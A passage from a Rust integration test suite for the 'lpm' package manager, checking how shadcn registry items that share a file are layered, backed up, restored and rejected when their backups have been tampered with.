            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        lpm(&p)
            .args(["add", "@t/a", "--yes", "--no-install-deps", "--no-skills"])
            .assert()
            .success();
        lpm(&p)
            .args([
                "add",
                "@t/b",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        p.write_file(
            &backup_rel("@t/b", "src/components/ui/shared.tsx"),
            "// TAMPER\n",
        );
        *a_files.lock().unwrap() =
            json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// A2\n" }]);
        let dry = lpm(&p)
            .args([
                "add",
                "@t/a",
                "--force",
                "--dry-run",
                "--json",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .unwrap();
        let real = lpm(&p)
            .args([
                "add",
                "@t/a",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .unwrap();
        assert!(!dry.status.success());
        assert!(!real.status.success());
    }

    // Part C: Dry-run Pre-Pass-2 catches tampered lower drop into surviving Pass-1 writer,
    // AND succeeds when transferring a valid skipped file from `@t/a` to `@t/c` while `@t/b` drops it.
    {
        *a_files.lock().unwrap() =
            json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// A\n" }]);
        *b_files.lock().unwrap() =
            json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// B\n" }]);
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file("src/components/ui/shared.tsx", "// U\n");
        lpm(&p)
            .args([
                "add",
                "@t/a",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&p)
            .args([
                "add",
                "@t/b",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        p.write_file(
            &backup_rel("@t/a", "src/components/ui/shared.tsx"),
            "// TAMPER\n",
        );
        *a_files.lock().unwrap() =
            json!([{ "path": "ui/a-only.tsx", "type": "registry:ui", "content": "// AONLY\n" }]);
        *b_files.lock().unwrap() =
            json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// B2\n" }]);
        let dry = lpm(&p)
            .args([
                "add",
                "@t/a",
                "@t/b",
                "--dry-run",
                "--json",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .unwrap();
        let real = lpm(&p)
            .args([
                "add",
                "@t/a",
                "@t/b",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .unwrap();
        assert!(
            !dry.status.success(),
            "dry-run must validate dropped lower backup into Pass-1 writer"
        );
        assert!(!real.status.success());

        // Valid transfer from @t/a to @t/c (skipped) while @t/b drops it.
        *a_files.lock().unwrap() =
            json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// Y\n" }]);
        *b_files.lock().unwrap() =
            json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// X\n" }]);
        *c_files.lock().unwrap() =
            json!([{ "path": "ui/other.tsx", "type": "registry:ui", "content": "// C\n" }]);
        let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p2,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        lpm(&p2)
            .args(["add", "@t/b", "--yes", "--no-install-deps", "--no-skills"])
            .assert()
            .success();
        lpm(&p2)
            .args([
                "add",
                "@t/a",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&p2)
            .args(["add", "@t/c", "--yes", "--no-install-deps", "--no-skills"])
            .assert()
            .success();
        *a_files.lock().unwrap() =
            json!([{ "path": "ui/a-only.tsx", "type": "registry:ui", "content": "// A\n" }]);
        *b_files.lock().unwrap() =
            json!([{ "path": "ui/b-only.tsx", "type": "registry:ui", "content": "// B\n" }]);
        *c_files.lock().unwrap() = json!([
            { "path": "ui/other.tsx", "type": "registry:ui", "content": "// C\n" },
            { "path": "ui/shared.tsx", "type": "registry:ui", "content": "// Y\n" }
        ]);
        lpm(&p2)
            .args([
                "add",
                "@t/a",
                "@t/b",
                "@t/c",
                "--dry-run",
                "--json",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&p2)
            .args([
                "add",
                "@t/a",
                "@t/b",
                "@t/c",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
    }

    // Part D (case-insensitive fs): Case-aliased top-layer drop restores lower layer cleanly.
    let probe = TempProject::empty(r#"{"name":"probe","version":"1.0.0"}"#);
    probe.write_file("probe.txt", "1");
    if probe.path().join("PROBE.TXT").exists() {
        *a_files.lock().unwrap() =
            json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// LOW\n" }]);
        *b_files.lock().unwrap() =
            json!([{ "path": "ui/Shared.tsx", "type": "registry:ui", "content": "// HIGH\n" }]);
        let p3 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p3,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        lpm(&p3)
            .args(["add", "@t/a", "--yes", "--no-install-deps", "--no-skills"])
            .assert()
            .success();
        lpm(&p3)
            .args([
                "add",
                "@t/b",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        *b_files.lock().unwrap() =
            json!([{ "path": "ui/other.tsx", "type": "registry:ui", "content": "// OTHER\n" }]);
        lpm(&p3)
            .args([
                "add",
                "@t/a",
                "@t/b",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        assert_eq!(
            p3.read_file("src/components/ui/shared.tsx"),
            "// LOW\n",
            "dropping case-aliased top layer while lower layer survives must restore lower bytes"
        );
        assert!(
            !p3.file_exists(&backup_rel("@t/b", "src/components/ui/Shared.tsx")),
            "dropped case-aliased top layer backup must not be orphaned"
        );
    }
}

#[tokio::test]
async fn shadcn_legacy_backfill_eulerian_cycles_convergent_mixed_and_dense_scale() {
    use sha2::{Digest as _, Sha256};

    let to_hex = |bytes: &[u8]| -> String { bytes.iter().map(|b| format!("{b:02x}")).collect() };
    let sha256_str = |s: &str| -> String {
        let mut hasher = Sha256::new();
        hasher.update(s.as_bytes());
        format!("sha256-{}", to_hex(&hasher.finalize()))
    };
    let backup_rel = |pkg: &str, manifest_path: &str| -> String {
        let mut hasher = Sha256::new();
        hasher.update(pkg.as_bytes());
        hasher.update([0]);
        hasher.update(manifest_path.as_bytes());
        format!(
            ".lpm/added-source-backups/{}.bak",
            to_hex(&hasher.finalize())
        )
    };

    let shadcn_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/r/top.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "top",
            "type": "registry:ui",
            "files": [{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// TOP\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    let make_native_ow = |p: &TempProject, pkg: &str, bak_content: &str, inst_content: &str| {
        let mp = "src/components/ui/shared.tsx";
        let rel = backup_rel(pkg, mp);
        p.write_file(&rel, bak_content);
        json!({
            "version": "1.0.0",
            "files": {
                mp: {
                    "source": "shared.tsx",
                    "digest": sha256_str(inst_content),
                    "action": "overwrite",
                    "originalDigest": sha256_str(bak_content)
                }
            }
        })
    };

    // Part A: 7-edge repeated-digest chain g:U->B, a:B->A, c:A->B, d:B->C, f:C->B, b:B->C, e:C->A.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        let u = "// U\n";
        let a = "// A\n";
        let b = "// B\n";
        let c = "// C\n";
        p.write_file("src/components/ui/shared.tsx", a);
        let pkgs = json!({
            "g": make_native_ow(&p, "g", u, b),
            "a": make_native_ow(&p, "a", b, a),
            "c": make_native_ow(&p, "c", a, b),
            "d": make_native_ow(&p, "d", b, c),
            "f": make_native_ow(&p, "f", c, b),
            "b": make_native_ow(&p, "b", b, c),
            "e": make_native_ow(&p, "e", c, a),
        });
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({ "schemaVersion": 3, "packages": pkgs }))
                .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st["packages"]["g"]["files"]["src/components/ui/shared.tsx"]["layer"].as_u64(),
            Some(1),
            "unique root g(U->B) must land at layer 1"
        );
        assert_eq!(
            st["packages"]["@t/top"]["files"]["src/components/ui/shared.tsx"]["layer"].as_u64(),
            Some(8),
            "@t/top must land at layer 8"
        );
        for pkg in ["@t/top", "e", "b", "f", "d", "c", "a", "g"] {
            lpm(&p).args(["remove", pkg]).assert().success();
        }
        assert_eq!(
            p.read_file("src/components/ui/shared.tsx"),
            u,
            "removing all 8 packages must restore user original U"
        );
        assert!(
            !p.file_exists("lpm-sources.json"),
            "all ownership records must clear cleanly"
        );
    }

    // Part B: 4-edge rootless cycle ph(A->B), pj(B->A), pa(A->B), pd(B->C) + manual-edit cycle.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        let a = "// A\n";
        let b = "// B\n";
        let c = "// C\n";
        p.write_file("src/components/ui/shared.tsx", c);
        let pkgs = json!({
            "ph": make_native_ow(&p, "ph", a, b),
            "pj": make_native_ow(&p, "pj", b, a),
            "pa": make_native_ow(&p, "pa", a, b),
            "pd": make_native_ow(&p, "pd", b, c),
        });
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({ "schemaVersion": 3, "packages": pkgs }))
                .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        for pkg in ["@t/top", "pd", "ph", "pa", "pj"] {
            lpm(&p).args(["remove", pkg]).assert().success();
        }
        assert_eq!(
            p.read_file("src/components/ui/shared.tsx"),
            a,
            "removing rootless 4-package cycle must restore user original A"
        );
        assert!(!p.file_exists("lpm-sources.json"));

        // Manual-edit cycle: C->A (dead), E->B, B->C, C->B, B->C (live, disk = C).
        let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p2,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        let e = "// E\n";
        p2.write_file("src/components/ui/shared.tsx", c);
        let pkgs2 = json!({
            "dead-ca": make_native_ow(&p2, "dead-ca", c, a),
            "p-eb": make_native_ow(&p2, "p-eb", e, b),
            "p-bc1": make_native_ow(&p2, "p-bc1", b, c),
            "p-cb": make_native_ow(&p2, "p-cb", c, b),
            "p-bc2": make_native_ow(&p2, "p-bc2", b, c),
        });
        p2.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({ "schemaVersion": 3, "packages": pkgs2 }))
                .unwrap(),
        );
        lpm(&p2)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st2: serde_json::Value =
            serde_json::from_str(&p2.read_file("lpm-sources.json")).unwrap();
        let mp = "src/components/ui/shared.tsx";
        assert_eq!(
            st2["packages"]["dead-ca"]["files"][mp]["layer"].as_u64(),
            Some(1),
            "dead edge C->A must sit below the live E->B->C->B->C trail"
        );
        assert_eq!(
            st2["packages"]["p-eb"]["files"][mp]["layer"].as_u64(),
            Some(2),
            "live trail root E->B must sit at layer 2"
        );
        let top_live_layer = st2["packages"]["p-bc1"]["files"][mp]["layer"]
            .as_u64()
            .unwrap()
            .max(
                st2["packages"]["p-bc2"]["files"][mp]["layer"]
                    .as_u64()
                    .unwrap(),
            );
        assert_eq!(top_live_layer, 5, "a B->C edge must land at layer 5");
    }

    // Part C: Convergent multi-hop chains & dead branch off live cycle.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        let mp = "src/components/ui/shared.tsx";
        p.write_file(mp, "// X\n");
        let pkgs = json!({
            "a1": make_native_ow(&p, "a1", "// U\n", "// Y\n"),
            "b1": make_native_ow(&p, "b1", "// E\n", "// K\n"),
            "b2": make_native_ow(&p, "b2", "// K\n", "// Y\n"),
            "c1": make_native_ow(&p, "c1", "// Y\n", "// Z\n"),
            "c2": make_native_ow(&p, "c2", "// Z\n", "// X\n"),
        });
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({ "schemaVersion": 3, "packages": pkgs }))
                .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        let l = |k: &str| st["packages"][k]["files"][mp]["layer"].as_u64().unwrap();
        assert_eq!(l("c1"), 4);
        assert_eq!(l("c2"), 5);
        assert!(l("b1") < l("b2") && l("b2") < l("c1") && l("a1") < l("c1"));

        let p2 = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p2,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p2.write_file(mp, "// B\n");
        let pkgs2 = json!({
            "z-cycle": make_native_ow(&p2, "z-cycle", "// B\n", "// A\n"),
            "m-top": make_native_ow(&p2, "m-top", "// A\n", "// B\n"),
            "z-dead1": make_native_ow(&p2, "z-dead1", "// A\n", "// D\n"),
            "a-dead2": make_native_ow(&p2, "a-dead2", "// D\n", "// E\n"),
        });
        p2.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({ "schemaVersion": 3, "packages": pkgs2 }))
                .unwrap(),
        );
        lpm(&p2)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st2: serde_json::Value =
            serde_json::from_str(&p2.read_file("lpm-sources.json")).unwrap();
        let l2 = |k: &str| st2["packages"][k]["files"][mp]["layer"].as_u64().unwrap();
        assert_eq!(
            (l2("z-dead1"), l2("a-dead2"), l2("z-cycle"), l2("m-top")),
            (1, 2, 3, 4)
        );
    }

    // Part D: Mixed existing-layer stacks + git-merged native/shadcn Create co-ownership.
    {
        let mp = "src/components/ui/shared.tsx";
        // D1: p1@1(U->A), p2@2(A->B), p3@3(B->C), unlayered n4(C->A), disk=A.
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// A\n");
        let mut p1 = make_native_ow(&p, "p1", "// U\n", "// A\n");
        p1["files"][mp]["layer"] = json!(1);
        let mut p2_rec = make_native_ow(&p, "p2", "// A\n", "// B\n");
        p2_rec["files"][mp]["layer"] = json!(2);
        let mut p3_rec = make_native_ow(&p, "p3", "// B\n", "// C\n");
        p3_rec["files"][mp]["layer"] = json!(3);
        let n4 = make_native_ow(&p, "n4", "// C\n", "// A\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": { "p1": p1, "p2": p2_rec, "p3": p3_rec, "n4": n4 }
            }))
            .unwrap(),
        );
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st: serde_json::Value = serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
        let l = |k: &str| st["packages"][k]["files"][mp]["layer"].as_u64().unwrap();
        assert_eq!(
            (l("p1"), l("p2"), l("p3"), l("n4"), l("@t/top")),
            (1, 2, 3, 4, 5)
        );

        // D2: p1@1(U->A), p2@2(A->B), unlayered p3(Create(A)), disk=A.
        let p_c = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p_c,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p_c.write_file(mp, "// A\n");
        let mut q1 = make_native_ow(&p_c, "q1", "// U\n", "// A\n");
        q1["files"][mp]["layer"] = json!(1);
        let mut q2 = make_native_ow(&p_c, "q2", "// A\n", "// B\n");
        q2["files"][mp]["layer"] = json!(2);
        let q3 = json!({
            "version": "1.0.0",
            "files": {
                mp: {
                    "source": "shared.tsx",
                    "digest": sha256_str("// A\n"),
                    "action": "create"
                }
            }
        });
        p_c.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": { "q1": q1, "q2": q2, "q3": q3 }
            }))
            .unwrap(),
        );
        lpm(&p_c)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st_c: serde_json::Value =
            serde_json::from_str(&p_c.read_file("lpm-sources.json")).unwrap();
        let lc = |k: &str| st_c["packages"][k]["files"][mp]["layer"].as_u64().unwrap();
        assert_eq!(lc("@t/top"), 4);
        let mut layers_c = vec![lc("q1"), lc("q2"), lc("q3")];
        layers_c.sort_unstable();
        assert_eq!(layers_c, vec![1, 2, 3]);

        // D3: Git-merged unlayered native Create(D) + layered shadcn Create(D, layer: 1) share layer 1.
        let p_m = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p_m,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p_m.write_file(mp, "// SHARED\n");
        let shared_dig = sha256_str("// SHARED\n");
        p_m.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "native-pkg": {
                        "version": "1.0.0",
                        "files": {
                            mp: {
                                "source": "shared.tsx",
                                "digest": shared_dig,
                                "action": "create"
                            }
                        }
                    },
                    "@r/btn": {
                        "version": "sha256:1111",
                        "source": {
                            "kind": "shadcn",
                            "url": "https://example.com/r/btn.json",
                            "itemDigest": "sha256:1111",
                            "itemName": "btn"
                        },
                        "files": {
                            mp: {
                                "source": "ui/shared.tsx",
                                "digest": shared_dig,
                                "action": "create",
                                "layer": 1
                            }
                        }
                    }
                }
            }))
            .unwrap(),
        );
        lpm(&p_m)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st_m: serde_json::Value =
            serde_json::from_str(&p_m.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st_m["packages"]["native-pkg"]["files"][mp]["layer"].as_u64(),
            Some(1),
            "git-merged native Create must co-locate at layer 1 with shadcn Create"
        );
        assert_eq!(
            st_m["packages"]["@r/btn"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        lpm(&p_m).args(["remove", "@t/top"]).assert().success();
        lpm(&p_m).args(["remove", "native-pkg"]).assert().success();
        assert_eq!(
            p_m.read_file(mp),
            "// SHARED\n",
            "removing native co-owner must preserve shared file for @r/btn"
        );
        lpm(&p_m).args(["remove", "@r/btn"]).assert().success();
        assert!(!p_m.file_exists(mp));
    }

    // Part E: O(N log N) scale guard on 400 dense self-loops (D->D) and 400 star-graph edges (A<->B_i).
    {
        let mp = "src/components/ui/shared.tsx";
        for kind in ["self_loops", "star"] {
            let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
            write_shadcn_project_configs(
                &p,
                json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
            );
            let a = "// CENTER\n";
            let a_dig = sha256_str(a);
            p.write_file(mp, a);
            let mut pkgs = serde_json::Map::new();
            if kind == "self_loops" {
                for i in 0..400usize {
                    let k = format!("loop-{i:04}");
                    pkgs.insert(
                        k,
                        json!({
                            "version": "1.0.0",
                            "files": {
                                mp: {
                                    "source": "shared.tsx",
                                    "digest": a_dig,
                                    "action": "overwrite",
                                    "originalDigest": a_dig
                                }
                            }
                        }),
                    );
                }
            } else {
                for i in 0..200usize {
                    let bi = sha256_str(&format!("// LEAF-{i}\n"));
                    let kx = format!("x-{i:04}");
                    let ky = format!("y-{i:04}");
                    pkgs.insert(
                        kx,
                        json!({
                            "version": "1.0.0",
                            "files": {
                                mp: {
                                    "source": "shared.tsx",
                                    "digest": bi,
                                    "action": "overwrite",
                                    "originalDigest": a_dig
                                }
                            }
                        }),
                    );
                    pkgs.insert(
                        ky,
                        json!({
                            "version": "1.0.0",
                            "files": {
                                mp: {
                                    "source": "shared.tsx",
                                    "digest": a_dig,
                                    "action": "overwrite",
                                    "originalDigest": bi
                                }
                            }
                        }),
                    );
                }
            }
            p.write_file(
                "lpm-sources.json",
                &serde_json::to_string_pretty(&json!({ "schemaVersion": 3, "packages": pkgs }))
                    .unwrap(),
            );
            let start = std::time::Instant::now();
            lpm(&p)
                .args([
                    "add",
                    "@t/top",
                    "--force",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .assert()
                .success();
            let elapsed = start.elapsed();
            assert!(
                elapsed < std::time::Duration::from_secs(10),
                "backfill for 400 {kind} records took {elapsed:?} (expected O(N log N))"
            );
            let st: serde_json::Value =
                serde_json::from_str(&p.read_file("lpm-sources.json")).unwrap();
            assert_eq!(
                st["packages"]["@t/top"]["files"][mp]["layer"].as_u64(),
                Some(401)
            );
        }
    }
}

#[tokio::test]
async fn shadcn_provenance_tampered_normal_splice_stray_backup_relink_dry_run_and_mode() {
    use sha2::{Digest as _, Sha256};

    let to_hex = |bytes: &[u8]| -> String { bytes.iter().map(|b| format!("{b:02x}")).collect() };
    let backup_rel = |pkg: &str, manifest_path: &str| -> String {
        let mut hasher = Sha256::new();
        hasher.update(pkg.as_bytes());
        hasher.update([0]);
        hasher.update(manifest_path.as_bytes());
        format!(
            ".lpm/added-source-backups/{}.bak",
            to_hex(&hasher.finalize())
        )
    };
    let sha256_str = |s: &str| -> String {
        let mut hasher = Sha256::new();
        hasher.update(s.as_bytes());
        format!("sha256-{}", to_hex(&hasher.finalize()))
    };

    let a_files = std::sync::Arc::new(std::sync::Mutex::new(json!([
        { "path": "ui/shared.tsx", "type": "registry:ui", "content": "// A1\n" }
    ])));
    let b_files = std::sync::Arc::new(std::sync::Mutex::new(json!([
        { "path": "ui/shared.tsx", "type": "registry:ui", "content": "// B1\n" }
    ])));

    let shadcn_server = MockServer::start().await;
    {
        let f = a_files.clone();
        Mock::given(method("GET"))
            .and(path("/r/a.json"))
            .respond_with(move |_req: &wiremock::Request| {
                ResponseTemplate::new(200).set_body_json(json!({
                    "name": "a",
                    "type": "registry:ui",
                    "files": f.lock().unwrap().clone()
                }))
            })
            .mount(&shadcn_server)
            .await;
    }
    {
        let f = b_files.clone();
        Mock::given(method("GET"))
            .and(path("/r/b.json"))
            .respond_with(move |_req: &wiremock::Request| {
                ResponseTemplate::new(200).set_body_json(json!({
                    "name": "b",
                    "type": "registry:ui",
                    "files": f.lock().unwrap().clone()
                }))
            })
            .mount(&shadcn_server)
            .await;
    }

    let mp = "src/components/ui/shared.tsx";

    // Part A: Normal Overwrite -> Overwrite relink must fail closed on tampered successor backup.
    {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// USER\n");
        lpm(&p)
            .args([
                "add",
                "@t/a",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&p)
            .args([
                "add",
                "@t/b",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let b_bak = backup_rel("@t/b", mp);
        p.write_file(&b_bak, "// TAMPERED\n");
        *a_files.lock().unwrap() =
            json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// A2\n" }]);
        let dry = lpm(&p)
            .args([
                "add",
                "@t/a",
                "--force",
                "--dry-run",
                "--json",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .unwrap();
        let real = lpm(&p)
            .args([
                "add",
                "@t/a",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .unwrap();
        assert!(
            !dry.status.success(),
            "dry-run must reject tampered successor backup on normal Overwrite->Overwrite splice"
        );
        assert!(
            !real.status.success(),
            "real delivery must reject tampered successor backup on normal Overwrite->Overwrite splice"
        );
        assert_eq!(
            p.read_file(&b_bak),
            "// TAMPERED\n",
            "rejected splice must not overwrite or delete tampered successor backup"
        );
    }

    // Part B: Action-less record with stray backup metadata fails closed on overwrite too.
    {
        *a_files.lock().unwrap() =
            json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// A_NEW\n" }]);
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// EXISTING\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "@t/a": {
                        "version": "sha256:1111",
                        "source": {
                            "kind": "shadcn",
                            "url": format!("{}/r/a.json", shadcn_server.uri()),
                            "itemDigest": "sha256:1111",
                            "itemName": "a"
                        },
                        "files": {
                            mp: {
                                "source": "ui/shared.tsx",
                                "digest": sha256_str("// OLD\n"),
                                "originalDigest": sha256_str("// OLD\n")
                            }
                        }
                    }
                }
            }))
            .unwrap(),
        );
        let dry = lpm(&p)
            .args([
                "add",
                "@t/a",
                "--force",
                "--dry-run",
                "--json",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .unwrap();
        let real = lpm(&p)
            .args([
                "add",
                "@t/a",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .unwrap();
        assert!(!dry.status.success());
        assert!(!real.status.success());
        assert!(
            String::from_utf8_lossy(&real.stderr)
                .contains("backup metadata without overwrite ownership")
        );
    }

    // Part C: Dry-run Pass 1 relink mutates preview state so batch Pre-Pass-2 matches real delivery.
    {
        *a_files.lock().unwrap() =
            json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// A1\n" }]);
        *b_files.lock().unwrap() =
            json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// B1\n" }]);
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        lpm(&p)
            .args(["add", "@t/a", "--yes", "--no-install-deps", "--no-skills"])
            .assert()
            .success();
        lpm(&p)
            .args([
                "add",
                "@t/b",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        // Force-relink @t/a (Create at layer 1 -> downgrades @t/b to Create) while @t/b drops shared.tsx.
        *a_files.lock().unwrap() =
            json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// A2\n" }]);
        *b_files.lock().unwrap() =
            json!([{ "path": "ui/b-only.tsx", "type": "registry:ui", "content": "// B_ONLY\n" }]);
        let dry_out = lpm(&p)
            .args([
                "add",
                "@t/a",
                "@t/b",
                "--force",
                "--dry-run",
                "--json",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .unwrap();
        assert!(dry_out.status.success());
        let dry_json: serde_json::Value = serde_json::from_slice(&dry_out.stdout).unwrap();
        let real_out = lpm(&p)
            .args([
                "add",
                "@t/a",
                "@t/b",
                "--force",
                "--json",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .unwrap();
        assert!(real_out.status.success());
        assert_eq!(p.read_file(mp), "// A2\n");
        let b_preview = dry_json["items"]
            .as_array()
            .unwrap()
            .iter()
            .find(|pkg| pkg["package"].as_str() == Some("@t/b"))
            .unwrap();
        assert!(
            b_preview["stale_files"]
                .as_array()
                .is_none_or(Vec::is_empty),
            "dry-run Pass 1 relink must downgrade @t/b before Pre-Pass-2 so no bogus restore is predicted: {b_preview}"
        );
    }

    // Part D (Unix): Self-same Overwrite(U->U) preserves user's 0o755 backup_mode across remove and relink.
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;

        *a_files.lock().unwrap() =
            json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// EXEC\n" }]);
        *b_files.lock().unwrap() =
            json!([{ "path": "ui/shared.tsx", "type": "registry:ui", "content": "// B_BODY\n" }]);
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p.write_file(mp, "// EXEC\n");
        std::fs::set_permissions(p.path().join(mp), std::fs::Permissions::from_mode(0o755))
            .unwrap();
        lpm(&p)
            .args([
                "add",
                "@t/a",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        lpm(&p)
            .args([
                "add",
                "@t/b",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
